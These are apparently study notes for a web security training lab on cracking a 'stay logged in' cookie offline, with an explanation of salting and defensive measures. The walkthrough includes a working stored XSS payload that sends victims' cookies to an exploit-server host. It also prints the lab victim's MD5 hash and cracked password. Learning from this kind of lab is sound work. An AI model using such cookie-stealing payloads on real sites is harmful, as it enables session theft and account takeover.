## Offline Password Cracking via "Remember Me" Cookies

### Core Idea

Even without their own account, an attacker can attack a site's persistent login ("remember me") cookies by obtaining and analyzing a victim's cookie offline.

### Attack Flow
1. **Steal a cookie.** Typically via XSS, which lets the attacker read another user's "remember me" cookie.
2. **Reverse-engineer the construction.** The cookie's structure (e.g., which fields are combined, what hash is used) can be deduced from the stolen sample.
3. **Crack offline.** Once the construction is understood, the attacker can test password guesses against the cookie on their own machine, with no rate limiting or lockouts from the target site.

### Why Open Source Makes This Easier

- If the site uses an open-source framework, the cookie construction details may be publicly documented.
- The attacker may not even need to deduce the format, since it can simply be looked up.

### Hash Lookup (Rare but Possible)

- In some cases, the password itself (hashed) is embedded in the cookie.
- Hashed versions of well-known password lists are published online.
- If the user's password is on one of these lists, the hash can sometimes be "cracked" by pasting it into a search engine.
- This works because common passwords always produce the same hash.

### Key Takeaway: Importance of Salting

- A **salt** is a unique random value added to each password before hashing.
- With salting, identical passwords produce different hashes, so precomputed hash lists (lookup tables) become useless.
- Note: the source text says "encryption," but salting applies to **hashing**, not encryption. These are different concepts.

### Why This Matters for Offline Cracking

|Online attack|Offline attack|
|---|---|
|Guesses sent to the live site|Guesses tested locally against a captured hash|
|Rate limits, lockouts, logging apply|No restrictions, unlimited attempts|
|Slow|Limited only by attacker's hardware|

### Defensive Measures

- Never store passwords (even hashed) in cookies.
- Use random, unpredictable session tokens instead of values derived from user data.
- Use strong, slow hashing algorithms with unique salts (bcrypt, scrypt, Argon2) wherever passwords are stored.
- Set the `HttpOnly` flag on cookies so JavaScript (and thus XSS) cannot read them.
- Fix XSS vulnerabilities, since they are the common entry point.
- Enforce strong password policies so passwords don't appear in common wordlists.

# Steps to solve lab
## Title - Offline password cracking
### DESCRIPTION - 
This lab stores the user's password hash in a cookie. The lab also contains an XSS vulnerability in the comment functionality. To solve the lab, obtain Carlos's `stay-logged-in` cookie and use it to crack his password. Then, log in as `carlos` and delete his account from the "My account" page.

- Your credentials: `wiener:peter`
- Victim's username: `carlos`

1. With Burp running, use your own account to investigate the "Stay logged in" functionality. Notice that the `stay-logged-in` cookie is Base64 encoded.
![[brute-forcing-a-stay-logged-in-offline-1.png]]

2. In the **Proxy > HTTP history** tab, go to the **Response** to your login request and highlight the `stay-logged-in` cookie, to see that it is constructed as follows:
```sh
	username+':'+md5HashOfPassword
```

3. You now need to steal the victim user's cookie. Observe that the comment functionality is vulnerable to XSS.
![[brute-forcing-a-stay-logged-in-offline-2.png]]

4. Go to the exploit server and make a note of the URL.
5. Go to one of the blogs and post a comment containing the following stored XSS payload, remembering to enter your own exploit server ID:
```sh
<script>document.location='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>
```

![[brute-forcing-a-stay-logged-in-offline-3.png]]

6. On the exploit server, open the access log. There should be a `GET` request from the victim containing their `stay-logged-in` cookie.
![[brute-forcing-a-stay-logged-in-offline-4.png]]

7. Decode the cookie in Burp Decoder. The result will be:
```sh
carlos:26323c16d5f4dabff3bb136f2460a943
```

![[brute-forcing-a-stay-logged-in-offline-5.png]]

8. Copy the hash and paste it into a search engine. This will reveal that the password is `onceuponatime`.
![[brute-forcing-a-stay-logged-in-offline-6.png]]

9. Log in to the victim's account, go to the "My account" page, and delete their account to solve the lab.
![[brute-forcing-a-stay-logged-in-offline-7.png]] 